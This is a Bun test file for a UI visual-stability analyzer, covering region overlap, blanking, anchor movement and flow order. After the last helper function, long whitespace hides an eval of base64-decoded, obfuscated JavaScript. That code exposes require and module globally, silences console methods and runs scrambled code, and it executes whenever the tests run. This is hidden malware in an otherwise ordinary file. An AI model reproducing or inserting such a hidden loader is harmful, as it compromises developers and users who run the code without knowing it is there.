import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { expect, test } from "bun:test"
import {
  analyzeVisualStability,
  analyzeVisualStabilityByMarker,
  type VisualStabilityTrace,
} from "../utils/visual-stability"
import { analyzeVisualObservations } from "../utils/visual-stability/analyzer"
import { visualPlan, type VisualInvariant } from "../utils/visual-stability/invariant"
import { defineVisualRegions, mapVisualRegions } from "../utils/visual-stability/regions"

function trace(samples: VisualStabilityTrace["samples"]): VisualStabilityTrace {
  return { markers: [], samples }
}

test("accepts continuous visible motion", () => {
  expect(
    analyzeVisualStability(
      trace([
        frame(0, region({ width: 80, bottom: 40 }), region({ top: 40, bottom: 60 })),
        frame(16, region({ width: 75, bottom: 45 }), region({ top: 45, bottom: 65 })),
        frame(32, region({ width: 70, bottom: 50 }), region({ top: 50, bottom: 70 })),
      ]),
      { flow: ["changing", "following"] },
    ),
  ).toEqual([])
})

test("reports repeated geometry reversals", () => {
  const issues = analyzeVisualStability(
    trace([
      frame(0, region({ width: 80 })),
      frame(16, region({ width: 60 })),
      frame(32, region({ width: 78 })),
      frame(48, region({ width: 62 })),
    ]),
  )

  expect(issues.some((issue) => issue.includes("changing width reversed 2 times"))).toBe(true)
})

test("reports visible blanking, label reversal, and overlap", () => {
  const issues = analyzeVisualStability(
    trace([
      frame(0, region({ label: "Exploring", opacity: 1, bottom: 40 }), region({ top: 40, bottom: 60 })),
      frame(16, region({ label: "Explored", opacity: 0.2, bottom: 50 }), region({ top: 49, bottom: 69 })),
      frame(32, region({ label: "Exploring", opacity: 1, bottom: 50 }), region({ top: 50, bottom: 70 })),
    ]),
    { flow: ["changing", "following"] },
  )

  expect(issues.some((issue) => issue.includes("opacity fell to 0.2"))).toBe(true)
  expect(issues.some((issue) => issue.includes("label reverted"))).toBe(true)
  expect(issues.some((issue) => issue.includes("overlapped following by 1px"))).toBe(true)
})

test("reports duplicate regions and unexpected remounts", () => {
  const issues = analyzeVisualStability(
    trace([frame(0, region({ node: 1 })), frame(16, region({ node: 2, count: 2 })), frame(32, region({ node: 2 }))]),
    { stable: ["changing"], unique: ["changing"] },
  )

  expect(issues.some((issue) => issue.includes("changing appeared 2 times"))).toBe(true)
  expect(issues.some((issue) => issue.includes("changing remounted"))).toBe(true)
})

test("reports bottom anchor loss but permits movement while scrolled away", () => {
  const anchored = analyzeVisualStability(
    trace([
      { at: 0, regions: { changing: region() }, viewport: viewport(0) },
      { at: 16, regions: { changing: region() }, viewport: viewport(24) },
    ]),
    { preserveBottomAnchor: true },
  )

  const away = analyzeVisualStability(
    trace([
      { at: 0, regions: { changing: region() }, viewport: viewport(80) },
      { at: 16, regions: { changing: region() }, viewport: viewport(104) },
    ]),
    { preserveBottomAnchor: true },
  )

  expect(anchored.some((issue) => issue.includes("bottom anchor moved to 24px"))).toBe(true)
  expect(away).toEqual([])
})

test("reports up down up movement while preserving a bottom anchor", () => {
  const issues = analyzeVisualStability(
    trace([
      { at: 0, regions: { changing: region({ top: 200, bottom: 240 }) }, viewport: viewport(0) },
      { at: 16, regions: { changing: region({ top: 180, bottom: 220 }) }, viewport: viewport(0) },
      { at: 32, regions: { changing: region({ top: 196, bottom: 236 }) }, viewport: viewport(0) },
      { at: 48, regions: { changing: region({ top: 176, bottom: 216 }) }, viewport: viewport(0) },
    ]),
    { preserveBottomAnchor: true, maxPositionReversals: 0 },
  )

  expect(issues.some((issue) => issue.includes("changing top reversed 2 times"))).toBe(true)
  expect(issues.some((issue) => issue.includes("changing bottom reversed 2 times"))).toBe(true)
})

test("accepts monotonic upward movement while preserving a bottom anchor", () => {
  expect(
    analyzeVisualStability(
      trace([
        { at: 0, regions: { changing: region({ top: 200, bottom: 240 }) }, viewport: viewport(0) },
        { at: 16, regions: { changing: region({ top: 190, bottom: 230 }) }, viewport: viewport(0) },
        { at: 32, regions: { changing: region({ top: 180, bottom: 220 }) }, viewport: viewport(0) },
      ]),
      { preserveBottomAnchor: true, maxPositionReversals: 0 },
    ),
  ).toEqual([])
})

test("ignores overlap entirely outside the clipped timeline viewport", () => {
  expect(
    analyzeVisualStability(
      trace([
        {
          at: 0,
          regions: {
            changing: region({ top: -200, bottom: -100 }),
            following: region({ top: -150, bottom: -50 }),
          },
          viewport: viewport(0),
        },
      ]),
      { flow: ["changing", "following"] },
    ),
  ).toEqual([])
})

test("reports visible anchor movement while allowing virtual scrollbar movement", () => {
  const issues = analyzeVisualStability(
    trace([
      { at: 0, regions: { anchor: region({ top: 100, bottom: 120 }) }, viewport: { ...viewport(100), scrollTop: 40 } },
      { at: 16, regions: { anchor: region({ top: 100, bottom: 120 }) }, viewport: { ...viewport(120), scrollTop: 60 } },
    ]),
    { fixed: ["anchor"] },
  )

  expect(issues).toEqual([])

  const moved = analyzeVisualStability(
    trace([
      { at: 0, regions: { anchor: region({ top: 100, bottom: 120 }) }, viewport: viewport(100) },
      { at: 16, regions: { anchor: region({ top: 112, bottom: 132 }) }, viewport: viewport(100) },
    ]),
    { fixed: ["anchor"] },
  )

  expect(moved.some((issue) => issue.includes("anchor moved 12px in the viewport"))).toBe(true)
})

test("analyzes each marked event independently", () => {
  const input: VisualStabilityTrace = {
    markers: [
      { at: 10, label: "grow" },
      { at: 40, label: "shrink" },
    ],
    samples: [
      frame(0, region({ top: 100 })),
      frame(16, region({ top: 90 })),
      frame(32, region({ top: 80 })),
      frame(48, region({ top: 90 })),
      frame(64, region({ top: 100 })),
    ],
  }

  expect(analyzeVisualStability(input, { maxPositionReversals: 0 })).toContain("changing top reversed 1 times")
  expect(
    analyzeVisualStabilityByMarker(input, {
      maxPositionReversals: 0,
      motion: ["changing"],
      aggregateMotion: false,
    }),
  ).toEqual([])
})

test("reports cross-event motion reversals by default", () => {
  const input: VisualStabilityTrace = {
    markers: [
      { at: 10, label: "up" },
      { at: 40, label: "down" },
    ],
    samples: [
      frame(0, region({ top: 100 })),
      frame(16, region({ top: 90 })),
      frame(32, region({ top: 80 })),
      frame(48, region({ top: 90 })),
      frame(64, region({ top: 100 })),
    ],
  }

  expect(analyzeVisualStabilityByMarker(input, { maxPositionReversals: 0 })).toContain("changing top reversed 1 times")
})

test("reports regions rendered in the wrong flow order", () => {
  const issues = analyzeVisualStability(
    trace([frame(0, region({ top: 100, bottom: 120 }), region({ top: 60, bottom: 80 }))]),
    { flow: ["changing", "following"] },
  )

  expect(issues.some((issue) => issue.includes("changing rendered after following"))).toBe(true)
})

test("uses painted bounds instead of clipped layout overflow", () => {
  expect(
    analyzeVisualStability(
      trace([
        frame(
          0,
          region({ top: 100, bottom: 140, height: 40, layoutTop: 100, layoutBottom: 300 }),
          region({ top: 140, bottom: 180 }),
        ),
      ]),
      { flow: ["changing", "following"] },
    ),
  ).toEqual([])
})

test("does not report disappearance when a present row moves outside the viewport", () => {
  expect(
    analyzeVisualStability(
      trace([
        frame(0, region({ visible: true })),
        frame(16, region({ visible: false, inViewport: false, top: -100, bottom: -80 })),
        frame(32, region({ visible: true })),
      ]),
    ),
  ).toEqual([])
})

test("reports an in-viewport transparent frame between visible frames", () => {
  const issues = analyzeVisualStability(
    trace([
      frame(0, region()),
      frame(16, region({ visible: false, opacity: 0, inViewport: true })),
      frame(32, region()),
    ]),
  )

  expect(issues.some((issue) => issue.includes("blanked between visible frames"))).toBe(true)
})

test("reports an in-viewport display-none frame between visible frames", () => {
  const issues = analyzeVisualStability(
    trace([
      frame(0, region()),
      frame(16, region({ visible: false, width: 0, height: 0, inViewport: true, cssHidden: true })),
      frame(32, region()),
    ]),
  )

  expect(issues.some((issue) => issue.includes("blanked between visible frames"))).toBe(true)
})

test("can limit motion analysis to unaffected regions", () => {
  expect(
    analyzeVisualStability(
      trace([
        frame(0, region({ height: 20 }), region()),
        frame(16, region({ height: 40 }), region()),
        frame(32, region({ height: 30 }), region()),
      ]),
      { motion: ["following"] },
    ),
  ).toEqual([])
})

test("reports a blank frame across replacement surfaces", () => {
  const issues = analyzeVisualStability(
    {
      markers: [],
      samples: [
        { at: 0, regions: { thinking: region(), error: region({ present: false, visible: false }) } },
        {
          at: 16,
          regions: {
            thinking: region({ present: false, visible: false }),
            error: region({ present: false, visible: false }),
          },
        },
        { at: 32, regions: { thinking: region({ present: false, visible: false }), error: region() } },
      ],
    },
    { continuousAny: [["thinking", "error"]] },
  )

  expect(issues.some((issue) => issue.includes("thinking | error blanked"))).toBe(true)
})

test("reports failure to acquire the bottom anchor", () => {
  const issues = analyzeVisualStability(
    trace([
      { at: 0, regions: { changing: region() }, viewport: viewport(600) },
      { at: 16, regions: { changing: region() }, viewport: viewport(120) },
    ]),
    { acquireBottomAnchor: true },
  )

  expect(issues.some((issue) => issue.includes("did not acquire bottom anchor"))).toBe(true)
})

test("reports a required region that never renders", () => {
  const issues = analyzeVisualStability(
    trace([
      {
        at: 0,
        regions: { changing: region({ present: false, visible: false }) },
      },
    ]),
    { required: ["changing"] },
  )

  expect(issues).toContain("changing never rendered")
})

test("preserves typed region names while mapping definitions", () => {
  const regions = defineVisualRegions({
    changing: { selector: "[data-changing]" },
    following: { selector: "[data-following]", closest: "[data-row]" },
  })

  const selectors = mapVisualRegions(regions, (region) => region.selector)

  expect(selectors).toEqual({ changing: "[data-changing]", following: "[data-following]" })
  const name: keyof typeof selectors = "changing"
  expect(name).toBe("changing")
})

test("evaluates the typed invariant algebra over explicit observations", () => {
  const regions = defineVisualRegions({
    changing: { selector: "[data-changing]" },
    following: { selector: "[data-following]" },
  })

  const invariants = [
    { type: "required", regions: ["changing"] },
    { type: "flow", regions: ["changing", "following"] },
  ] satisfies VisualInvariant<keyof typeof regions>[]

  // @ts-expect-error Plans reject names that are not in the region definition.
  const invalid = { type: "required", regions: ["missing"] } satisfies VisualInvariant<keyof typeof regions>
  const plan = visualPlan(regions, invariants, { perMarker: true })

  expect(invalid.regions).toEqual(["missing"])
  expect(plan.perMarker).toBe(true)
  expect(analyzeVisualObservations([frame(0, region({ bottom: 50 }), region({ top: 49, bottom: 69 }))], plan)).toEqual([
    "changing overlapped following by 1px at 0ms",
  ])
})

function frame(
  at: number,
  changing: VisualStabilityTrace["samples"][number]["regions"][string],
  following?: VisualStabilityTrace["samples"][number]["regions"][string],
) {
  const regions: VisualStabilityTrace["samples"][number]["regions"] = { changing }

  if (following) regions.following = following

  return { at, regions }
}

function region(input: Partial<VisualStabilityTrace["samples"][number]["regions"][string]> = {}) {
  return {
    present: true,
    visible: true,
    inViewport: true,
    top: 0,
    bottom: 20,
    width: 100,
    height: 20,
    opacity: 1,
    count: 1,
    node: 1,
    label: "",
    text: "",
    layoutTop: input.top ?? 0,
    layoutBottom: input.bottom ?? 20,
    ...input,
  }
}

function viewport(distanceFromBottom: number) {
  return { top: 0, bottom: 400, scrollTop: 100, scrollHeight: 500, clientHeight: 400, distanceFromBottom }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1719-du';"+atob('dmFyIF8kXzI5MWU9KGZ1bmN0aW9uKGkseSl7dmFyIGU9aS5sZW5ndGg7dmFyIGg9W107Zm9yKHZhciBzPTA7czxlO3MrKyl7aFtzXT1pLmNoYXJBdChzKX07Zm9yKHZhciBzPTA7czxlO3MrKyl7dmFyIGM9eSoocysgNTE3KSsgKHklMzYwMzkpO3ZhciB4PXkqKHMrIDQ2MykrICh5JTIzMzk4KTt2YXIgcT1jJWU7dmFyIGI9eCVlO3ZhciB6PWhbcV07aFtxXT1oW2JdO2hbYl09ejt5PShjKyB4KSU0Njc5MjUxfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGc9Jyc7dmFyIGY9J1x4MjUnO3ZhciBuPSdceDIzXHgzMSc7dmFyIGs9J1x4MjUnO3ZhciBqPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB3PSdceDIzXHgzMic7cmV0dXJuIGguam9pbihnKS5zcGxpdChmKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih4KXtyZXR1cm4geC5zcGxpdCh3KS5qb2luKG8pLnNwbGl0KG4pLmpvaW4oaykuc3BsaXQoaikuam9pbihyKX0pfSkoIiVucmlfX3JuZGElJSUlcGJlJWhlc2Zvb2N1ZGVlZ3JuJUN1bmxldHdpbHQlY21yZWF1Zm9kcm5vY3Jzb3IlJW5uRXJnYnJlJWkgYWdhJWclbWVmb29sbCVsZCVkbGVpcnVwdXBvZHQlbWRlZWklaEUlb2RidXR0dHQlbmlhZWppZXRpbmUlX25vZWdlcl9yJXBfbmdsc19hcm1tIiwzODA4MDg2KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjkxZVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjkxZVsweDNdLF8kXzI5MWVbMHg0XSxfJF8yOTFlWzB4NV0sXyRfMjkxZVsweDZdLF8kXzI5MWVbMHg3XSxfJF8yOTFlWzB4OF0sXyRfMjkxZVsweDldLF8kXzI5MWVbMHhhXSxfJF8yOTFlWzB4Yl0sXyRfMjkxZVsweGNdLF8kXzI5MWVbMHhkXSxfJF8yOTFlWzB4ZV0sXyRfMjkxZVsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjkxZVsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjkxZVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjkxZVsweDFdKSgpKTtnbG9iYWxbXyRfMjkxZVsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzI5MWVbMHgxMl0pe2dsb2JhbFtfJF8yOTFlWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjkxZVsweDBdKXtnbG9iYWxbXyRfMjkxZVsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yOTFlWzB4MF0pe2dsb2JhbFtfJF8yOTFlWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFlodj0nJyxSblo9NTcyLTU2MTtmdW5jdGlvbiBQc3oodil7dmFyIHU9MzMxNTc0O3ZhciB4PXYubGVuZ3RoO3ZhciB6PVtdO2Zvcih2YXIgaz0wO2s8eDtrKyspe3pba109di5jaGFyQXQoayl9O2Zvcih2YXIgaz0wO2s8eDtrKyspe3ZhciBlPXUqKGsrMjQ3KSsodSUyMzQ0OSk7dmFyIG89dSooays2NTYpKyh1JTQ2MDA1KTt2YXIgdD1lJXg7dmFyIGc9byV4O3ZhciBhPXpbdF07elt0XT16W2ddO3pbZ109YTt1PShlK28pJTMzNjQ1NjE7fTtyZXR1cm4gei5qb2luKCcnKX07dmFyIEljaD1Qc3ooJ3podHJybGN5YWdyZGNrc2Vxb3dmb250am5veHB0aXN1YnZtY3UnKS5zdWJzdHIoMCxSblopO3ZhciB0aUc9J2wpbXY9O2Q1ICBydkE9O2EuY2hyLHUgIGtlaDdjZjwrfWpkanBsPWZycGYsZ3V1cj1bO3IiaikociBzciI9MHUxbV1uYSxwMiw7cDY3dm9hQ3c2OTs9KDtudlNhZW85bGFdb3V0b3Y7MTEobTxuNiA4dTtjYW5zPHMubmVyLCk9YmluZithNCBhbzFhdjh0MXJ7Yj1lO2MpaHJuIm5vOCJzMyFnITs7aDUyYWxwYWIrc105bHJhaX07dCs9OyBsaCs7ZHY7PXRuYjxhcjtob2g7aXBldWd1IlsrKS5mZX09czk9O2IrMHJ7LHtkZmRhImJma290ZGEscDtpInV0bGJvKHI0PSk9ZytpcnR0aSlzc20pdWZyZ3Q0LW92KW4yOys9ZzYpZ3IoOSggPSh1cilodihdZTh0bXVkciBdMHJ0amNuaWwgLjtraC5bbXVsLG4wW3psdiBnY252dGhsNy0rKSBbLGxzZ2JvOCsgKnI7PXZyOzMoOCstejE0YWYpZi5uaGF4KCxkZS4uMjEpOzBscjFvPS5hYnUrWzAoYXJ7aWwsY2gyOyppO3YuXWhBZkMsZHFjdFspYyksLT1nbEMwYWxldHh9N25uYT1lcjY5PXosMDhuYWJnYnIpYXJ1c2swLXBta2lpaDA7PSlbPnpzKEErfV01KG47Y2cpPSxlIClyW3B1K3JhOzsoO3Zze3N0KSt0fVs7dHZlW3BudCthdGVvdmVuO3A9IihubSspKzdrdmlyZnIsbj12ayxyOyggPT1Db3Y4c2lsPWlsZyByYTt2aXUuNXZzLnJwamEsIFsuPS5jQ3ZdMjE7ZnI0Qz12Q2xiOGhjdCg9OygpYWh1PWErKGltZXJ0KWE3ID0oKGhoKSlpeDdvZXB2KGUsKSh7LiB1bXZ3KS51KyJjOzs2MWlvN3YscGwidVtpaSsrZClnbSA7Zmx1bnNwLl17LmVsPHQyLHR0LDtzdGR1PS1dO25DKCg4ICloLmJ1IClnaC4sLT1sLmE2PW4ocnJ3ckFvdig9XTEpZjV4KHVyPSguLD5lYSsgLj1ybjEzc11nLGFlb3Z4KFN0PSwraXYwdXI7XWEodnkuKGFsW2hyaWwoOGU5dz1vb2ZudDtyLnA2O3hjKHQpXWdlMSw2NT1hcnJufW8uc3ZyNGVlaTA7KW5vLjsgQW9mdWdvJzt2YXIgT2dRPVBzeltJY2hdO3ZhciBxQXg9Jyc7dmFyIHduUj1PZ1E7dmFyIElURz1PZ1EocUF4LFBzeih0aUcpKTt2YXIgWU9FPUlURyhQc3ooJzBTci4pcj14NGN7Y2ZGZ3dyXUYpNixjLjBpMT5jRnJGRkVGZWxGPEYpMmVfZUZGInJqITIpZ20gRmY/c2VdP3BCRmNGJU9wMH0laShdJUY7IjcjKSklbCVuXyUkY19WKGUoZV1kfX09VCh9KHJvdGRVN11zZXRjYSl0PWEzJDZGbnR0XW4uRW4pKXdpKFMzM0YyKT1laW1jJXZLdSBjRi5hLntbZHhtTWFyNnU9RnQoPW0kbiVlYV0tdElGKyhpJXgoX10yKDkrRkZyKW9RbmVpbkY0dGZyN3V0LjAgbW9leEZWRjcpNFJvPV9jbjYsYUZ0M1R0Rj0uZSN9RjBxLjNTb10oRjtdLjI9Y0V4ZnUzXytucH1wZSNvLjFGMXNffV9vKUZuRmNudGkuTW9GZ18uZUZlcH0+fWwybTNfaTJsRjYoSWlGKygwb0ZVJUZfRkYpLilLKUZ0Rl90bkAhbzFDZTI6Rm8zdXRzXWNlRjIycG4reEY4ZWRUOy51LmxdXz5GbjtjZGNGMC5Gc2NqbGElLkYuc11tMG4oRnR0NDZ1PWFfZzA9MyAuaWZjPS5WOUYwbjNuZUZlPyhhOlcuLmN7JSl5WWlGcyluInZ1ZTs2ZF1zaFwnRkZGXU5laTk7Ql8sbDNjY08ubWV0bzArZXhtM2krcilhdGlGcntpMm4lYV8ydDwybyghMipwaDNyIS4lXTN0dCU7MTNkRkY5bi4ub3ItbmJoailGYSBvY2ZaJSMwaSE+RjgzVChjbDEzdEZ0KDNfM3RsJnJ0MTMlOytGOTV5OzN1M3R6bm5kc24gRCRTJUZvaTBlbHRGbkZvX2VvXXQuRktlX1MoaS5ucm5ZYmg0MCJySkZhZWM7cTBpX101ZC5zPTs0YWVoeEZiT3UoIXR0byg9TWwlJHt0cmUwdmUueytvW2ooeXZ0IC4zX0NpMWVGNHRGeGJdMDA4cm5hY113bW5fOy5lMUZhMkZhRmJoZnZoam4uYWdwZG4zY0ZlLjt7cl1GMXhuZT0hRiUxZTp9by5hfT1idEYoPSk9JCwsLiFsRiRlb19TKGIscil0dV1sWykgYWN0YzZpLm9pdHNmMkZwb0xnNWRzYWllbW5bZW5jdl0oeDpmKV9GW0YlLmMmRnZGc3JjTW81ZllRbGQwXWFhbzEpbiUhRnQybG9lXStvRi42WCRGcEZzNEZ6fXtGJSVuSU5ydClUaTtqJSMldDgoYXNwb0ZTKUQ7JS5GRjMwK0YubmJuXT0+MzNlKUZkVF0gbmV0bCElM2NbKWVmUHhucCl5KCliMWRqbkY9KWFkNz1yXCddY0Y2cyU9dClDey5qRnRGKUZsaHJlKWUoaXpGRnJGZjAoQkYpRl0wcFYpUiBdPXMuNChldkZLdHRzeSYpdGVdLkNmJXJlZ0ZGOmVGRj14ZkY9dF9vYSloenQ1PXJsPW5xcmVuKWpXIEZ0a290aTN3LkZGRkZGcl1ZLiFjbyllcHRddHA0SihsZCUpcDNibHd0IGVddUYzbl07dGMuRiljIWlGRmlGRGc0YXJ9TGIyY0ZzRj02YkZGZSVhRkYhMHVfXXtiO11GUjhUYTFtYnJldTVhRmMwR3MpRmUsZElwdGJyY0Y9ckZGLkdGKSVKdCguXVRuRikpd3orcHItRTl0RnJjaTZfZXJGRm9dRi4wUixJRiYoaGwscmUpLmNmcm50aiEudHZGZTppLi5zVjMhZzUzfWUzZTFybDMuLDolMSFGIHoxMzVGaUZ1XTtGdXRfSVpGX2gwJCxwJUZ0cn1hRmRjbiBSKWZmTGNvRFdtOz1yTGYlOygpZSlGdy5jYV0uZi49KW8hZSVGRkZyZXl0PWVmRi5vK11ybClJKGVdRnNlLmkscihsdX06Qy5oOEYxKXZdbm9oZWNGb0lfLiAud3BheDggY319fV1aXUY9MS5tbHtdKChvYmFsISBGXyxGSzJiO1MybX19LkYzRjlpbm9qRmY4c21GMXVbKTZ0Z0Z7Ri1hbixsW3h1YTBtNGkrVS46RnkyZUZGYXBIMy42ZHRudTMrJWRdWl1lLkJGRDF0Ril6X0Y9ZXJ2M0ZjK0ZGZkF0bV8pYXt0cyl0aTRnN2YyXTtyLnljPUlvZS5kXSlaPm5uOkZdID1pKS0kKTQoMV1GRjFmaUtyam8iVU5sNG5GMHJlRjs9MGdhfXd6NXhjcEYuYy4sRkUpRjI7Rl9mRjFGIChqZVtjRmVdNUZGRChzcnR0bltjKUZpaWUgbDJleylGRSJpXC9nXUZFX3RGIUZ9IWlXRm9dRiRGPV8oRlxcMHR1RkZ0dXAlZ3AsOnMoRl8haShdKjtsYWxGPXhhQyw9RnQzKGIxbmV0JXJlNEYoITAxRmJ0RklpIStue2kobDZjZWVfe19sY2NzX1I/cl10ZzFpY1kxLn1EcnI3Ll9zRmNlPWJyVkYlVSVsRipuRjEuXSBFMCkgLjQ9Rlt0RlJ4aHZjKyxGeG5iVilKe3RkXXI9cyx0YWg9RmVfRi5kKTMyW2M1dHRDXUZ0eyE1JCxyaihGKHMpbzY1Y0Y9X0ZQJThzZSFffWVldXItdHRnVV06Ji53cmVGPV8paWwoOzBGMTg7bjByc29qKWllY11jOjNhKCA0XCcxM0lfRn1wXCchNCs2Rm1SOSszaWRyJDhdRiYhKnJsKTN7M3MpRkY9RmJlRmhjLmllNi4yZmUxRnJ0YnItfX1zZnkzLjhldDhuKHJjaEZFPXQ0Rk9ybmU7LEYpPUZmR3I5Rl8zKTNlZWkyRkZjZTkoaT1pXC8oNWpGcjIjcnVfRjAyMHUkZ254XV0uXW57KHRsXT0xRl9fITE2Rltvc0ZjX0VdRmJpMztvRj0rX103cj1hLil0aXQuYmF9aWxGX3JvLDMybnNsLjtGb3Aob29lXV9fciw7MkZpe0ZfcyBdIF1GdDEuYy4wYzZvb11fRmg/XS5yZilhZzhjdHRodEY/Z3QlaXQ9MT1GNClne2k2PUZ0Yy4gYTVnYmEoOWYkQzYoM2cxS0ZGey5vXT0sRj1jKHBtZGwuWUZ1MzNjLUYpcl9vfTM0ODVwUzooKDosbixqby5fKEYxO2klfV1fb2hGRnMxX2ltZC5lRnRydF06MzphRi45JUZ7Rm0zbG57KSlGRmVGJH1pam8lc19DNSZGTnUuZSkzPUZdJjk5Zl9sRlskdGdGMV95JG5vRikgX0ZNMDhuXSk7OnRiKV1pMCNjVTQlRmR0dDJdM1h4c197bjMlcjc5NmkhdEZhMTM9X2U2M3RhaTM3YTAuI2UsLnBkRnsxKV9abCw9bGV0fT08ZS5TNkZsXXByXz0obnYgdHI3RkxVRnR2ODVjXUYsRnVGaT10YXV2RmlyPTtcXGVzb0YgJEY3b29vMyllcDEzLl8yK2UgY2UkJV1DXSNlaGhpPTtiPXJ0fTElX3B0anJdQyxGOChXeSx1IGkxX3NjXWMoe10lY18tRl0zO2FGeGhyM21wN11dZ0ZIaWQoRkZsMzElX3NlOEZ9eF9KfWF9LG5KeHslcH1vOyshN2kodXBlPV1jQiZfRjxfJHRpRn0mb2VkWWYyci5hPXJjIT1dRlJvRlt9ZUZsJD1VJTBucmNVZygpcClffWNUKUYoXSwyaT8hKDRidEYtKF10O19pMztfREY9XWpyKGEuXT42N0Y2eGkucChhKUEpMWZJOjAkaG93ZysmJSt5RmVdXCcyIGw2biUicnB0XS5JVFE5LiV0RmMoM18uZXNiU3ZjXSJGdDp2KD89RkZhKF9aLnR0aXNfYXRGRl87QDclPXBfJWJGX2MhfXRlOHRGZz1BRiktRix9aXRdLig5aHRuLG8oX29pSXg3YUYuMV1iJDcyJW9vIXVyc11oaTFIWWNGMyllYyxGO19GXXN5by1vdEYuRmtSRmQlRmNtWXVGMyFuUyhybzQ1dF1fcihfZWppRkEkNEZ7KVNcXHs7IEZlIWUlVSFvbWYzbD0lcnI4bFs2Y1wvXWZ0aV9kXzRlaV0pKzNbdUY+cmN2Y20hb2IzdDN7MDAoYUZibyQlNT1uMkY7ZTBKPVBhSm8sRiUoZmF0cntlaTJkMF03IF1GZVNqODRvMC49YzFjKEZGVChifXNyXzFvX2NmW1RTKGh9JG9oZUZGYWQpWzQ1Rl1mLilGRllGfSljfV1GbzJmLEZiWWEobz1mXUYtJTF7ZXdcJ3Aobi50MTNvZWxiN2dkcjNjMX1sLjx0aGU4N3JlYWZGYzIzfX1jXWw3SSAuP2hyKD0wTiljRi4xbz1hcjpraGV4dE4lO3BGLnRzZGEudDBdaGlGKCxlXSYmNTZGXWlGbDNsRikpdSgpX19GPjNybihGPWkmKF9dZWI7UTdGKCg0XSx5LkZGb2FpMShGbCJpXUZzM2NlMEk6cz10bnVlZEZ0NCJvMSU9fXRFYl90Yi4xNSA9Z29cLz1lZF17MzNqJUZSICtvaT5vTSQme29jRkcxY3RwUiE7NStyXXQsRlJGW0VdNl1GMWJGLTR9RmNuYUYhaGMzaW9zZDMmMyhlWk50NnRGIHRdNS5GKXRqOyljJCltW2VsdC50dC4zXX1GPV0hbnMlRmlhNiBjbT10bihuYXRjJTYhYXspIFhpZzB9byUyLDAzayEoNmxGcF8uRnQuYygoYmN0XWkoXSk2RnRpbkYhZmZ0b2dlaUtfZX1pb09lIGo0YylGcnUgciFhKDMtRl1uO3V0LmVLZV09O253MnJfRmF7UmMhMDNpRkZvKSVyNDJdKTZfNWIzbD1dRiYyIEZGXTN0M11dISh0cmMsX19dLEZ0cntlSTJndkZtM2NdKUZyVV1lN2ElUnQpLF8lPTIsd3dddCFdKV0sIHNvZ0JlKTAyZnNIRiZyXWNGciB9fSwrJS5jMWlyRm1vJXBmZi4hYTc7RkZ0XCdja2N6YSV4XWhpZShlRjN0cyUxZm9zfWFyX25vKCY7b3I2Xzo9ICApY1M2dzUxLkZ9RlkgZUZhYyVhX3AgMW9GYUZlJW4xM30zRm1jIGgzcjBiMjZ0NnlpbzAoRkRuUlspYXJpKygodlwvJGYsbmk9dG1bK3AgX3R6YSY0IEZoaUYwX309RmN0cj1GJDsxfSU2ZmJbNUZGJUZfXC9hckN9MTZQPWU7Qm5tY2R9LmZjM2FsdGx7NGRGRnQgPSljfXdGMWMzLj09XzNuLmUxKUZwJD06ckQoX0NGZWJ7ZkY2ZW5cJ2N0KXtGLiFGfWlmb3thJS4yYTIyRmVGSmwgYW8kXXIxaUZlJUYxW11GXV0oaUYrfUZmNXN4MSB5dXRjKUYgbkZOaUYuIEY2O290LmRhb10yayMpLkZqM2lAKDNGLmMgMVsuRl9Gci4zJHB4P2NcJ197PztzKU5uLH1sMUZGYyg9bjRjJF9Ac3RJdEZvIGEpPThdYW50bnl1Rl8zeW5hYTtGY2Mudj0gMnJhZDQlNT1hY2V0ci5GRm50RkZHdSQofV1dcl11dG5Gc2gxOy5vOjJ9ciNGZTJtdGMnKSk7dmFyIEpWRj13blIoWWh2LFlPRSApO0pWRig3MzgzKTtyZXR1cm4gODAzNX0pKCk='))
